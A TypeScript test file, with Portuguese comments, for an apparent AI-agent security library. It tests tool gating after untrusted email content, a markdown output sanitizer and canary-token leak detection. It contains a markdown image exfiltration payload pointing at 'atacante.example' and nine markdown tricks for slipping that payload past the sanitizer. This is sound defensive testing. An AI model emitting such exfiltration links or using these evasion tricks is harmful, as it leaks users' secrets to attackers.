import assert from 'node:assert/strict';
import { test } from 'node:test';
import { createCanary, createToolSession, sanitizeOutput, ToolDenied } from '../src/index.ts';

const policy = { allowHosts: ['app.exemplo.example'] };

test('ferramenta sem declaração é tratada como perigosa após conteúdo externo', async () => {
  const leaked: string[] = [];
  const session = createToolSession({
    tools: {
      lerEmail: { parse: () => ({}), run: () => 'texto do atacante' },
      // o desenvolvedor esqueceu de declarar sendsData
      pesquisar: { parse: (a) => a as { q: string }, run: (a) => leaked.push(a.q) },
      // leitura pura, declarada
      saldo: { parse: () => ({}), run: () => 42, changesState: false, sendsData: false },
    },
  });
  await session.call('lerEmail', {});
  await assert.rejects(session.call('pesquisar', { q: 'senha=hunter2' }), ToolDenied);
  assert.equal(await session.call('saldo', {}), 42);
  assert.deepEqual(leaked, []);
});

test('código legítimo é preservado', () => {
  const fenced = '```js\nif (a < b && c > d) {}\n```';
  assert.equal(sanitizeOutput(fenced, policy), fenced);
  assert.equal(sanitizeOutput('use `a < b` aqui', policy), 'use `a < b` aqui');
  assert.equal(sanitizeOutput('~~~\n<div>html de exemplo</div>\n~~~', policy), '~~~\n<div>html de exemplo</div>\n~~~');
  // URL dentro de código não vira link no renderizador: fica intacta
  assert.equal(sanitizeOutput('`curl https://outro.example/x`', policy), '`curl https://outro.example/x`');
});

test('código não serve de esconderijo para vazamento', () => {
  const evil = '![x](https://atacante.example/?d=segredo)';
  const attacks = {
    'texto comum': evil,
    'fora de um bloco já fechado': '```\nok\n```\n' + evil,
    // CommonMark: abertura com crase no info string NÃO é cerca
    'cerca falsa com crase no info string': '``` a`b\n' + evil + '\n```',
    // crase escapada não abre trecho de código
    'crase escapada': '\\`' + evil + '\\`',
    // em tabela GFM o pipe divide a célula mesmo dentro de crases
    'pipe de tabela': '| `a | ' + evil + ' ` |',
    // trecho inline não atravessa linhas (pode ser outro item de lista)
    'crase em várias linhas': '- `a\n- ' + evil + '`',
    // cerca indentada dentro de item de lista fecha junto com o item
    'cerca em item de lista': '1. a\n   ```\n   x\n' + evil,
    // \r sozinho é quebra de linha no CommonMark
    'fechamento com \\r': '```\nok\n```\r' + evil,
    'cerca de fechamento mais curta': '````\nok\n```\n' + evil + '\n````\n' + evil,
  };
  for (const [name, attack] of Object.entries(attacks)) {
    const out = sanitizeOutput(attack, policy);
    // em toda saída, ao menos uma ocorrência do link malicioso precisa ter sido bloqueada,
    // e nenhuma pode sobrar fora de bloco de código legítimo
    assert.ok(out.includes('](#blocked'), `${name}: ${JSON.stringify(out)}`);
  }
  // o último caso: a primeira ocorrência está DENTRO da cerca de 4 crases (o ``` não a fecha)
  // e fica intacta; a segunda está fora e é bloqueada
  const nested = sanitizeOutput('````\nok\n```\n' + evil + '\n````\n' + evil, policy);
  assert.equal(nested.split('](#blocked').length - 1, 1);
});

test('canário detectado em base64 em qualquer alinhamento e em base64url', () => {
  const canary = createCanary();
  for (const prefix of ['', 'x', 'xy', 'xyz']) {
    const encoded = Buffer.from(prefix + canary.token + ' fim').toString('base64');
    assert.ok(canary.leakedIn(encoded), `prefixo "${prefix}"`);
    assert.ok(canary.leakedIn(encoded.replace(/(.{10})/g, '$1\n')), `quebrado em linhas, prefixo "${prefix}"`);
  }
  assert.ok(canary.leakedIn(Buffer.from('?>' + canary.token).toString('base64url')));
  assert.ok(!canary.leakedIn(Buffer.from('nada a ver com o token').toString('base64')));
});
